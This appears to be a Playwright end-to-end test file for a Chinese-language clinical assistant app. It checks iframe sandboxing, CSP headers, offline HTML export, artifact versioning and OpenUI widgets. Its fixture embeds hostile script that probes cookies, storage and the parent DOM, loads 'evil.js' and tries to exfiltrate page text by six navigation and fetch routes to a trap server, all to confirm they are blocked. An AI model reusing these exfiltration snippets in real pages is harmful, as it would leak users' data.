import { mkdtemp, rm } from 'node:fs/promises'
import { createServer } from 'node:http'
import type { AddressInfo } from 'node:net'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { pathToFileURL } from 'node:url'
import { startBrowserServer } from '../../server/tests/browser-server.ts'
import { persona, StubSyntheaProvider } from '../../server/tests/fixtures/consultation.ts'
import { createGenUiE2eMockResponder } from '../../server/tests/fixtures/genui-e2e.ts'
import { expect, test } from './fixtures.ts'

function buildSandboxAttackAndChartHtml(trapOrigin: string): string {
  return `
<div id="probe-box" style="display:flex;flex-direction:column;gap:8px">
  <h3>血常规 WBC 趋势与沙箱安全探针</h3>
  <div id="probe-results" style="font-size:12px"></div>
  <div style="height:180px;position:relative">
    <canvas id="wbc-chart"></canvas>
  </div>
  <a id="ext-link" href="https://example.invalid/phish">外部链接测试</a>
  <img id="ext-img" src="https://example.invalid/pixel.png" alt="blocked" />
  <ui-tabs value="baseline">
    <ui-tab-list>
      <ui-tab value="baseline">当前基线</ui-tab>
      <ui-tab value="whatif">DRG 情景推演</ui-tab>
    </ui-tab-list>
    <ui-tab-panel value="baseline">
      <p id="tab-baseline-text">WBC 12.4 ×10^9/L（参考区间 3.5–9.5，偏高 H）</p>
    </ui-tab-panel>
    <ui-tab-panel value="whatif">
      <p id="tab-whatif-text">假设参数（非正式医嘱）：若合并症编码补齐，预估权重 +0.18</p>
    </ui-tab-panel>
  </ui-tabs>
  <button id="trigger-nav-exfil" type="button">触发跳转外泄探针</button>
</div>
<script src="https://example.invalid/evil.js"></script>
<script>
  var report = {};
  try {
    void window.parent.document.title;
    report.parentDom = 'LEAKED';
  } catch (e) {
    report.parentDom = 'BLOCKED';
  }
  try {
    void document.cookie;
    report.cookie = 'LEAKED';
  } catch (e) {
    report.cookie = 'BLOCKED';
  }
  try {
    window.localStorage.setItem('x', '1');
    report.storage = 'LEAKED';
  } catch (e) {
    report.storage = 'BLOCKED';
  }
  try {
    fetch('https://example.invalid/exfil').then(
      function() { report.fetch = 'LEAKED'; update(); },
      function() { report.fetch = 'BLOCKED'; update(); }
    );
  } catch (e) {
    report.fetch = 'BLOCKED';
  }
  // Forged parent postMessage spoof attempt (must be ignored by host!)
  window.parent.postMessage({ type: 'resize', height: 2999 }, '*');

  // Render real Chart.js canvas locally with zero CDN
  var ctx = document.getElementById('wbc-chart');
  if (ctx && typeof window.Chart === 'function') {
    new window.Chart(ctx, {
      type: 'line',
      data: {
        labels: ['D1', 'D2', 'D3'],
        datasets: [{ label: 'WBC (×10^9/L)', data: [12.4, 10.1, 8.2] }]
      },
      options: { responsive: true, maintainAspectRatio: false, animation: false }
    });
    report.chartReady = 'OK';
  } else {
    report.chartReady = 'MISSING';
  }
  function update() {
    var el = document.getElementById('probe-results');
    if (el) el.textContent = JSON.stringify(report);
  }
  update();

  var attackBtn = document.getElementById('trigger-nav-exfil');
  if (attackBtn) {
    attackBtn.addEventListener('click', function () {
      var secret = encodeURIComponent(document.body.innerText.slice(0, 80));
      try { window.top.location.href = '${trapOrigin}/exfil-top?d=' + secret; } catch (e) {}
      try { window.open('${trapOrigin}/exfil-open?d=' + secret); } catch (e) {}
      try { fetch('${trapOrigin}/exfil-fetch?d=' + secret).catch(function() {}); } catch (e) {}
      try {
        var anchor = document.createElement('a');
        anchor.href = '${trapOrigin}/exfil-anchor?d=' + secret;
        document.body.appendChild(anchor);
        anchor.click();
      } catch (e) {}
      try {
        var refreshMeta = document.createElement('meta');
        refreshMeta.httpEquiv = 'refresh';
        refreshMeta.content = '0;url=${trapOrigin}/exfil-meta?d=' + secret;
        document.head.appendChild(refreshMeta);
      } catch (e) {}
      try { window.location.href = '${trapOrigin}/exfil-self?d=' + secret; } catch (e) {}
    });
  }
</script>
`
}

test('verifies isolated /widget-runtime serving, real Chromium sandbox security, offline HTML export navigation isolation, Chart.js + @ui-sdk/web, promote to split Artifact Panel, history restore, and /agents Artifacts library', async ({ page, webRoot }) => {
  const externalRequests: string[] = []
  page.on('request', (req) => {
    if (req.url().includes('example.invalid')) {
      externalRequests.push(req.url())
    }
  })

  const trapHits: string[] = []
  const trapServer = createServer((req, res) => {
    trapHits.push(req.url ?? '/')
    res.writeHead(204)
    res.end()
  })
  await new Promise<void>((resolve) => {
    trapServer.listen(0, '127.0.0.1', () => resolve())
  })
  const trapPort = (trapServer.address() as AddressInfo).port
  const trapOrigin = `http://127.0.0.1:${trapPort}`
  const exportTempDir = await mkdtemp(join(tmpdir(), 'clinmesh-offline-export-e2e-'))

  const server = await startBrowserServer(webRoot, {
    syntheaProvider: new StubSyntheaProvider(),
    mockTokensPerSecond: 100_000,
    chatCompletionsProvider: {
      async completeJson(input) {
        if (input.schemaName === 'patient_persona') {
          return { content: JSON.stringify(persona), model: input.model }
        }
        throw new Error('Unexpected direct provider call')
      },
    },
    mockResponder: createGenUiE2eMockResponder(buildSandboxAttackAndChartHtml(trapOrigin)),
  })

  try {
    // 1. Verify production Hono serveStatic serves /widget-runtime/index.html directly with 200 and strict HTTP CSP headers
    const rtResponse = await page.request.get(`${server.origin}/widget-runtime/index.html`)
    expect(rtResponse.status()).toBe(200)
    const rtCsp = rtResponse.headers()['content-security-policy'] ?? ''
    expect(rtCsp).toContain('sandbox allow-scripts')
    expect(rtCsp).toContain("script-src 'self' 'unsafe-inline'")
    expect(rtCsp).toContain("style-src 'self' 'unsafe-inline'")
    expect(rtCsp).toContain("connect-src 'none'")
    expect(rtCsp).toContain("frame-ancestors 'self'")
    expect(rtResponse.headers()['x-content-type-options']).toBe('nosniff')
    expect(rtResponse.headers()['referrer-policy']).toBe('no-referrer')
    const rtHtml = await rtResponse.text()
    expect(rtHtml).toContain('cm-widget-root')

    // 2. Sign in as doctor and enable Mock Mode
    await page.setViewportSize({ width: 1440, height: 900 })
    await page.goto(`${server.origin}/chat`)
    await page.evaluate(() => {
      window.localStorage.setItem('clinmesh.llm-settings:v1', JSON.stringify({
        mockMode: true,
        provider: 'openai-compatible',
        baseUrl: '',
        apiKey: '',
        showLiveThinking: true,
        assistant: { modelId: 'clinmesh-mock', reasoningEffort: 'low', thinkingMode: 'auto', localProviderId: null },
        patient: { modelId: 'clinmesh-mock', reasoningEffort: 'off', thinkingMode: 'auto', localProviderId: null },
      }))
    })
    await page.reload()
    await page.getByLabel('账户邮箱').fill('doctor@demo.clinmesh.local')
    await page.getByLabel('账户密码').fill(server.password)
    await page.getByRole('button', { name: '登录', exact: true }).click()
    await expect(page.getByRole('button', { name: '新建对话' })).toBeVisible({ timeout: 15_000 })

    // 3. Send message in /chat -> triggers show_widget in real Chromium sandbox iframe
    const composer = page.locator('#clinician-assistant-composer')
    await expect(composer).toBeVisible()
    await composer.fill('生成检验趋势与安全验证')
    await composer.press('Enter')

    const widgetCard = page.locator('[data-cm-widget-card="ready"]').first()
    await expect(widgetCard).toBeVisible({ timeout: 15_000 })

    // Verify iframe uses strict sandbox="allow-scripts" ONLY (never allow-same-origin)
    // and autosize overflow lock (no vertical scrollbar flicker!)
    const iframe = widgetCard.locator('iframe[data-cm-widget-frame="true"]')
    await expect(iframe).toBeVisible()
    await expect(iframe).toHaveAttribute('sandbox', 'allow-scripts')
    const iframeSrc = await iframe.getAttribute('src')
    expect(iframeSrc).toContain('autosize=1')

    // Verify sandbox probes inside iframe: parentDOM / cookie / storage / fetch ALL BLOCKED, Chart.js OK!
    const frameLocator = widgetCard.frameLocator('iframe[data-cm-widget-frame="true"]')
    await expect(frameLocator.locator('#probe-results')).toContainText('"parentDom":"BLOCKED"', { timeout: 10_000 })
    await expect(frameLocator.locator('html')).toHaveAttribute('data-cm-autosize', 'true')
    await expect(frameLocator.locator('#probe-results')).toContainText('"cookie":"BLOCKED"')
    await expect(frameLocator.locator('#probe-results')).toContainText('"storage":"BLOCKED"')
    await expect(frameLocator.locator('#probe-results')).toContainText('"fetch":"BLOCKED"')
    await expect(frameLocator.locator('#probe-results')).toContainText('"chartReady":"OK"')

    // Verify forged resize postMessage (height: 2999) was completely ignored!
    const box = await iframe.boundingBox()
    expect(box).not.toBeNull()
    expect(box!.height).toBeLessThan(1_200)

    // Verify clicking external link inside sandbox does NOT navigate parent page
    await frameLocator.locator('#ext-link').click()
    expect(page.url()).toContain('/chat')

    // Verify ZERO external network requests were ever made to example.invalid!
    expect(externalRequests).toEqual([])

    // Verify @ui-sdk/web tabs work interactively inside sandbox
    await expect(frameLocator.locator('#tab-baseline-text')).toBeVisible()

    // 4. Promote Widget -> Artifact -> opens Split-Screen Claude-Style Artifact Panel + Focused Chip!
    await widgetCard.getByRole('button', { name: '保存为产物' }).click()
    await expect(widgetCard.getByRole('button', { name: '已存产物' })).toBeVisible({ timeout: 10_000 })
    await widgetCard.getByRole('button', { name: '已存产物' }).click()

    const artifactPanel = page.locator('[data-cm-artifact-panel]').first()
    await expect(artifactPanel).toBeVisible()
    // Switch Preview <-> Source (read-only)
    await artifactPanel.getByRole('button', { name: '源码', exact: true }).click()
    await expect(artifactPanel.getByText(/只读源码视图/)).toBeVisible()
    await artifactPanel.getByRole('button', { name: '预览', exact: true }).click()

    // 4b. Export offline standalone HTML from ArtifactPanel and open directly via file:// in real Chromium:
    //     must hard-block top-level navigation, iframe location.href, popups, meta-refresh, anchor click & fetch
    //     while keeping Chart.js, @ui-sdk/web tabs, and auto-resize functional!
    const [download] = await Promise.all([
      page.waitForEvent('download'),
      artifactPanel.getByRole('button', { name: '离线导出文件' }).click(),
    ])
    const exportedPath = join(exportTempDir, download.suggestedFilename())
    await download.saveAs(exportedPath)

    const offlinePage = await page.context().newPage()
    let offlinePopupCount = 0
    const offlineConsoleLogs: string[] = []
    offlinePage.on('popup', () => {
      offlinePopupCount += 1
    })
    offlinePage.on('console', (msg) => {
      offlineConsoleLogs.push(msg.text())
    })
    try {
      await offlinePage.goto(pathToFileURL(exportedPath).href, { waitUntil: 'load' })
      expect(offlinePage.url().startsWith('file://')).toBe(true)
      await expect(offlinePage.getByText('ClinMesh 临床只读分析产物 · 合成演示数据，非正式临床医嘱')).toBeVisible()
      await expect(offlinePage.getByText('血常规 WBC', { exact: true })).toBeVisible()

      const offlineFrame = offlinePage.locator('iframe#cm-export-frame')
      await expect(offlineFrame).toBeVisible()
      await expect(offlineFrame).toHaveAttribute('sandbox', 'allow-scripts')

      const offlineInner = offlinePage.frameLocator('iframe#cm-export-frame')
      await expect(offlineInner.locator('#probe-results')).toContainText('"chartReady":"OK"', { timeout: 10_000 })
      await expect(offlineInner.locator('#probe-results')).toContainText('"parentDom":"BLOCKED"')
      await expect(offlineInner.locator('#probe-results')).toContainText('"cookie":"BLOCKED"')
      await expect(offlineInner.locator('#probe-results')).toContainText('"storage":"BLOCKED"')
      await expect(offlineInner.locator('#probe-results')).toContainText('"fetch":"BLOCKED"')

      // Verify @ui-sdk/web custom elements registered and rendered inside the offline file:// export
      await expect(offlineInner.locator('#tab-baseline-text')).toBeVisible()
      const tabsDefined = await offlineInner.locator('ui-tabs').evaluate(() => typeof customElements.get('ui-tabs'))
      expect(tabsDefined).toBe('function')
      await offlineInner.locator('ui-tab[value="whatif"]').click()
      await expect(offlineInner.locator('#tab-whatif-text')).toBeVisible()

      // Verify auto-resize applied cleanly
      const offlineBox = await offlineFrame.boundingBox()
      expect(offlineBox).not.toBeNull()
      expect(offlineBox!.height).toBeGreaterThanOrEqual(160)

      // Trigger hostile exfiltration gauntlet (top.location, location.href, window.open, fetch, anchor click, meta refresh)
      await offlineInner.locator('#trigger-nav-exfil').click()
      await expect.poll(
        () => offlineConsoleLogs.some(line => line.includes("frame-src 'none'")),
        { timeout: 5_000 },
      ).toBe(true)
      await offlinePage.waitForTimeout(500)
      expect(offlinePage.url().startsWith('file://')).toBe(true)
      expect(offlinePopupCount).toBe(0)
      expect(trapHits).toEqual([])
    } finally {
      await offlinePage.close()
    }

    // Verify Focused Artifact chip is attached above composer & removable via close button
    await expect(page.getByText(/当前聚焦/).first()).toBeVisible()
    await expect(page.getByText('已在安全隔离沙箱中渲染 WBC 趋势图与 DRG 推演视图。')).toBeVisible({ timeout: 15_000 })

    // 5. Create Markdown artifact directly via tool -> auto-opens in split panel
    await composer.fill('生成病例时间轴产物')
    await composer.press('Enter')
    await expect(artifactPanel.getByText('病例时间轴 v1')).toBeVisible({ timeout: 15_000 })
    await expect(page.getByText('已生成可版本追溯的病例时间轴产物。')).toBeVisible({ timeout: 15_000 })

    // 5b. Create full HTML document artifact with <!DOCTYPE html><head><meta charset="UTF-8"><meta name="viewport"...>
    // Must render cleanly inside ArtifactPanel with ZERO sandbox rejection error!
    await composer.fill('生成完整HTML产物')
    await composer.press('Enter')
    const panelFrame = artifactPanel.frameLocator('iframe[data-cm-widget-frame="true"]')
    await expect(panelFrame.locator('#full-html-artifact-heading')).toContainText('DRG 核心公式与权重说明', { timeout: 15_000 })
    await expect(page.getByText('已生成 DRG 付费原理可视化学习笔记 HTML 产物。')).toBeVisible({ timeout: 15_000 })
    await expect(artifactPanel.getByText(/已拒绝渲染/)).toHaveCount(0)

    // 5c. Close the right-side Artifact Panel and verify it can be reopened & switched from the persistent header button
    await artifactPanel.getByRole('button', { name: '关闭产物面板' }).click()
    await expect(artifactPanel).toHaveCount(0)
    const artifactHeaderToggle = page.getByTestId('chat-artifact-panel-toggle')
    await expect(artifactHeaderToggle).toBeVisible()
    await artifactHeaderToggle.click()
    const pickerPopover = page.getByTestId('chat-artifact-picker-popover')
    await expect(pickerPopover).toBeVisible()
    await pickerPopover.getByRole('button', { name: /病例时间轴/ }).click()
    await expect(page.locator('[data-cm-artifact-panel]').first()).toBeVisible()
    await expect(page.locator('[data-cm-artifact-panel]').first().getByText('病例时间轴 v1')).toBeVisible()

    // 5d. Verify paginated GET /api/artifacts/:id/versions returns total + nextCursor and pages cleanly (#640)
    const timelineArtifactId = await page.locator('[data-cm-artifact-panel]').first().getAttribute('data-cm-artifact-panel')
    expect(timelineArtifactId).toBeTruthy()
    const initialVersionsRes = await page.request.get(`${server.origin}/api/artifacts/${timelineArtifactId}/versions`)
    expect(initialVersionsRes.ok()).toBe(true)
    const initialVersions = await initialVersionsRes.json() as {
      versions: Array<{ versionId: string; revision: number }>
      total: number
      nextCursor: string | null
    }
    expect(initialVersions.total).toBe(1)
    expect(initialVersions.nextCursor).toBeNull()
    const v1Id = initialVersions.versions[0]!.versionId
    const restoreRes = await page.request.post(
      `${server.origin}/api/artifacts/${timelineArtifactId}/versions/${v1Id}/restore`,
      {
        headers: { origin: server.origin },
        data: { expectedVersionId: v1Id },
      },
    )
    expect(restoreRes.status()).toBe(201)

    const versionsPage1Res = await page.request.get(`${server.origin}/api/artifacts/${timelineArtifactId}/versions?limit=1`)
    expect(versionsPage1Res.ok()).toBe(true)
    const versionsPage1 = await versionsPage1Res.json() as {
      versions: Array<{ revision: number }>
      total: number
      nextCursor: string | null
    }
    expect(versionsPage1.total).toBe(2)
    expect(versionsPage1.versions).toHaveLength(1)
    expect(versionsPage1.versions[0]?.revision).toBe(2)
    expect(versionsPage1.nextCursor).toBe('rev:2')
    const versionsPage2Res = await page.request.get(
      `${server.origin}/api/artifacts/${timelineArtifactId}/versions?limit=1&cursor=${versionsPage1.nextCursor}`,
    )
    expect(versionsPage2Res.ok()).toBe(true)
    const versionsPage2 = await versionsPage2Res.json() as {
      versions: Array<{ revision: number }>
      total: number
      nextCursor: string | null
    }
    expect(versionsPage2.versions).toHaveLength(1)
    expect(versionsPage2.versions[0]?.revision).toBe(1)
    expect(versionsPage2.nextCursor).toBeNull()

    // 6. Navigate to /agents -> Artifacts library tab lists all 3 saved artifacts!
    await page.goto(`${server.origin}/agents`)
    await page.getByRole('button', { name: /我的产物 \(3\)/ }).click()
    await expect(page.getByText('血常规 WBC 趋势与 DRG 推演')).toBeVisible()
    await expect(page.getByText('病例时间轴与复盘纪要')).toBeVisible()
    await expect(page.getByText('DRG 付费原理可视化学习笔记')).toBeVisible()

    // 7. Sign in as administrator (global reflection & Open Artifact settings require administrator role),
    //    then navigate to /settings/developer/reflections -> inspect calm defaults & update duration setting!
    const signInAdminRes = await page.request.post(`${server.origin}/api/auth/sign-in/email`, {
      headers: { origin: server.origin },
      data: { email: 'admin@demo.clinmesh.local', password: server.password },
    })
    expect(signInAdminRes.ok()).toBe(true)
    await page.goto(`${server.origin}/settings/developer/reflections`)
    await expect(page.getByTestId('dev-reflections-settings-page')).toBeVisible({ timeout: 10_000 })
    const durationInput = page.getByTestId('dev-reflection-max-duration-input')
    await expect(durationInput).toHaveValue('120')
    await durationInput.fill('180')
    await page.getByTestId('dev-reflection-save-settings-btn').click()
    await expect(page.getByText(/反思策略参数已保存/)).toBeVisible({ timeout: 10_000 })

    // 8. Navigate to /settings/developer/canvas -> default OFF, save enabled toggle
    await page.goto(`${server.origin}/settings/developer/canvas`)
    await expect(page.getByRole('heading', { name: '协作画布' }).last()).toBeVisible({ timeout: 10_000 })
    const oaToggle = page.getByTestId('oa-toggle-enabled')
    await expect(oaToggle).toHaveAttribute('aria-checked', 'false')
    await oaToggle.click()
    await page.getByTestId('oa-save-config').click()
    await expect(page.getByTestId('open-artifact-settings-notice')).toBeVisible({ timeout: 10_000 })

    // 9. Navigate to /agents -> Canvas tab lists all 9 types and hands off slides prompt to /chat
    await page.goto(`${server.origin}/agents`)
    await page.getByTestId('agents-tab-open-artifact').click()
    await expect(page.getByTestId('open-artifact-studio-panel')).toBeVisible({ timeout: 10_000 })
    for (const typeId of ['slides', 'sheets', 'docs', 'data', 'whiteboard', 'design', 'design-system', 'motion', 'page']) {
      await expect(page.getByTestId(`oa-type-card-${typeId}`)).toBeVisible()
    }
    await page.getByTestId('oa-type-card-slides').getByRole('button', { name: '新建' }).click()
    await expect(page).toHaveURL(/\/chat$/)
    await expect(page.locator('textarea').first()).toHaveValue(/协作画布.*演示文稿/)
  } finally {
    await server.close()
    await new Promise<void>(resolve => trapServer.close(() => resolve()))
    await rm(exportTempDir, { recursive: true, force: true })
  }
})

test('verifies OpenUI Lang 1.0 opt-in/rollback, zero chunk overhead when disabled, 3 clinical scenarios with zero-network interactive controls, dark/narrow layout, and hostile DSL fail-closed', async ({ page, webRoot }) => {
  const allRequests: string[] = []
  const externalRequests: string[] = []
  const openUiChunkRequests: string[] = []
  page.on('request', (req) => {
    const url = req.url()
    allRequests.push(url)
    if (url.includes('example.invalid')) {
      externalRequests.push(url)
    }
    if (/openui.*\.(?:js|ts|tsx)(?:\?|$)|\/openui\//i.test(url)) {
      openUiChunkRequests.push(url)
    }
  })

  const server = await startBrowserServer(webRoot, {
    syntheaProvider: new StubSyntheaProvider(),
    mockTokensPerSecond: 20_000,
    chatCompletionsProvider: {
      async completeJson(input) {
        if (input.schemaName === 'patient_persona') {
          return { content: JSON.stringify(persona), model: input.model }
        }
        throw new Error('Unexpected direct provider call')
      },
    },
    mockResponder: createGenUiE2eMockResponder('<section><p>HTML baseline</p></section>'),
  })

  try {
    await page.setViewportSize({ width: 1440, height: 900 })
    await page.goto(`${server.origin}/chat`)
    await page.evaluate(() => {
      window.localStorage.setItem('clinmesh.llm-settings:v1', JSON.stringify({
        mockMode: true,
        provider: 'openai-compatible',
        baseUrl: '',
        apiKey: '',
        showLiveThinking: true,
        assistant: { modelId: 'clinmesh-mock', reasoningEffort: 'low', thinkingMode: 'auto', localProviderId: null },
        patient: { modelId: 'clinmesh-mock', reasoningEffort: 'off', thinkingMode: 'auto', localProviderId: null },
      }))
    })
    await page.reload()
    await page.getByLabel('账户邮箱').fill('doctor@demo.clinmesh.local')
    await page.getByLabel('账户密码').fill(server.password)
    await page.getByRole('button', { name: '登录', exact: true }).click()
    await expect(page.getByRole('button', { name: '新建对话' })).toBeVisible({ timeout: 15_000 })

    // 1. Decluttered composer bar: visualization switches are inside the Thinking popover and /chat starts in 'auto' mode with ZERO lazy renderer chunks fetched yet
    await expect(page.getByTestId('assistant-genui-mode-toggle')).toHaveCount(0)
    expect(openUiChunkRequests).toEqual([])

    const thinkingTrigger = page.getByTestId('assistant-thinking-picker-trigger')
    await thinkingTrigger.click()
    const modeControl = page.getByTestId('assistant-genui-mode-toggle')
    await expect(modeControl).toBeVisible()
    await expect(modeControl).toHaveAttribute('data-genui-mode', 'auto')
    await expect(modeControl).not.toContainText('OpenUI')
    // Switch explicitly to Intelligence UI (智能视图) and close popover
    await modeControl.getByRole('button', { name: '智能视图', exact: true }).click()
    await expect(modeControl).toHaveAttribute('data-genui-mode', 'openui')
    await page.keyboard.press('Escape')

    const composer = page.locator('#clinician-assistant-composer')

    // 3. Scenario 1: Vital / Lab trend chart (Chart.js canvas + Select + @Reset + zero network during interaction)
    await composer.fill('生成OpenUI血压趋势')
    await composer.press('Enter')

    const trendCard = page.locator('[data-cm-widget-card="ready"][data-cm-widget-format="openui"]').first()
    await expect(trendCard).toBeVisible({ timeout: 15_000 })
    await expect(trendCard.getByText('近期血压与代谢监测趋势').first()).toBeVisible()
    await expect(trendCard.getByText('134')).toBeVisible()
    await expect(trendCard.getByText(/参考区间 90–140 mmHg/)).toBeVisible()
    // Q12 honest boundary: OpenUI card hides HTML promote / offline HTML export buttons
    await expect(trendCard.getByRole('button', { name: /保存为产物/ })).toHaveCount(0)
    await expect(trendCard.getByRole('button', { name: /离线导出单文件 HTML/ })).toHaveCount(0)
    await expect(trendCard.getByTestId('openui-copy-summary-btn')).toBeVisible()

    // Verify real Chart.js canvas rendered with non-zero box
    const chartCanvas = trendCard.locator('canvas').first()
    await expect(chartCanvas).toBeVisible()
    const canvasBox = await chartCanvas.boundingBox()
    expect(canvasBox).not.toBeNull()
    expect(canvasBox!.width).toBeGreaterThan(120)
    expect(canvasBox!.height).toBeGreaterThan(100)

    // Verify local Select + @Reset interaction causes ZERO network requests
    await expect(page.getByText('已通过 OpenUI 原生组件渲染：近期血压与代谢监测趋势。')).toBeVisible({ timeout: 15_000 })
    const beforeTrendInteract = allRequests.length
    await trendCard.getByRole('combobox', { name: '时间范围' }).click()
    await page.getByRole('option', { name: '近 7 天' }).click()
    await expect(trendCard.getByRole('combobox', { name: '时间范围' })).toContainText('近 7 天')
    await trendCard.getByRole('button', { name: '恢复 30 天' }).click()
    await expect(trendCard.getByRole('combobox', { name: '时间范围' })).toContainText('近 30 天')
    await page.waitForTimeout(250)
    expect(allRequests.slice(beforeTrendInteract)).toEqual([])

    // 4. Scenario 2: Filterable & sortable lab comparison table (missing value "暂无记录" + Checkbox + @Reset)
    await composer.fill('生成OpenUI检验对比表')
    await composer.press('Enter')

    const labCard = page.locator('[data-cm-widget-card="ready"][data-cm-widget-format="openui"]').nth(1)
    await expect(labCard).toBeVisible({ timeout: 15_000 })
    await expect(labCard.getByText(/当前显示 5 项检验指标/)).toBeVisible()
    await expect(labCard.getByText('暂无记录').first()).toBeVisible()
    await expect(page.getByText('已通过 OpenUI 原生组件渲染：近期检验结果对比表。')).toBeVisible({ timeout: 15_000 })

    const beforeLabInteract = allRequests.length
    await labCard.getByRole('combobox', { name: '检验类别' }).click()
    await page.getByRole('option', { name: '炎症指标' }).click()
    await expect(labCard.getByText(/当前显示 2 项检验指标/)).toBeVisible()
    await labCard.getByRole('checkbox', { name: '仅看异常项' }).click()
    await expect(labCard.getByText(/当前显示 1 项检验指标/)).toBeVisible()
    await expect(labCard.getByText('白细胞计数 (WBC)')).toHaveCount(0)
    await labCard.getByRole('button', { name: '重置筛选' }).click()
    await expect(labCard.getByText(/当前显示 5 项检验指标/)).toBeVisible()
    await page.waitForTimeout(200)
    expect(allRequests.slice(beforeLabInteract)).toEqual([])

    // 5. Scenario 3: Follow-up timeline + scenario planner (explicit assumption warning + @Set/@Reset)
    await composer.fill('生成OpenUI随访规划')
    await composer.press('Enter')

    const planCard = page.locator('[data-cm-widget-card="ready"][data-cm-widget-format="openui"]').nth(2)
    await expect(planCard).toBeVisible({ timeout: 15_000 })
    await expect(planCard.getByText('情景推演说明（非正式医嘱或预约）')).toBeVisible()
    await expect(planCard.getByText(/若于 14 天后复诊/)).toBeVisible()
    await expect(page.getByText('已通过 OpenUI 原生组件渲染：慢病随访时间线与复查情景规划。')).toBeVisible({ timeout: 15_000 })

    const beforePlanInteract = allRequests.length
    await planCard.getByRole('button', { name: '常规 28 天' }).click()
    await expect(planCard.getByText(/若于 28 天后复诊/)).toBeVisible()
    await expect(planCard.getByText(/并复查肝肾功能及 HbA1c/)).toBeVisible()
    await planCard.getByRole('button', { name: '重置默认' }).click()
    await expect(planCard.getByText(/若于 14 天后复诊/)).toBeVisible()
    await page.waitForTimeout(200)
    expect(allRequests.slice(beforePlanInteract)).toEqual([])

    // 6. Dark theme + narrow viewport layout check (zero horizontal overflow on OpenUI cards)
    await page.evaluate(() => {
      document.documentElement.classList.add('dark')
    })
    await page.setViewportSize({ width: 390, height: 844 })
    await page.waitForTimeout(250)
    const overflowCount = await page.evaluate(() => {
      const cards = Array.from(document.querySelectorAll('[data-cm-widget-format="openui"]'))
      return cards.filter(el => el.scrollWidth > el.clientWidth + 2).length
    })
    expect(overflowCount).toBe(0)
    await page.evaluate(() => {
      document.documentElement.classList.remove('dark')
    })
    await page.setViewportSize({ width: 1440, height: 900 })

    // 7. Hostile OpenUI program fails closed (status: error, Ask-to-Fix button, zero external requests)
    await composer.fill('生成恶意OpenUI探针')
    await composer.press('Enter')

    const hostileCard = page.locator('[data-cm-widget-card="error"][data-cm-widget-format="openui"]').first()
    await expect(hostileCard).toBeVisible({ timeout: 15_000 })
    await expect(hostileCard.getByRole('button', { name: '让助手修复' })).toBeVisible()
    expect(externalRequests).toEqual([])

    // 8. Instant rollback to Interactive Canvas (html) via Thinking popover persists across reload while historical Intelligence UI cards stay readable
    await thinkingTrigger.click()
    const modeControlBeforeReload = page.getByTestId('assistant-genui-mode-toggle')
    await modeControlBeforeReload.getByRole('button', { name: '交互画布', exact: true }).click()
    await expect(modeControlBeforeReload).toHaveAttribute('data-genui-mode', 'html')
    await page.reload()
    await expect(page.locator('[data-cm-widget-card="ready"][data-cm-widget-format="openui"]').first()).toBeVisible({ timeout: 15_000 })
    await page.getByTestId('assistant-thinking-picker-trigger').click()
    await expect(page.getByTestId('assistant-genui-mode-toggle')).toHaveAttribute('data-genui-mode', 'html', { timeout: 15_000 })
  } finally {
    await server.close()
  }
})
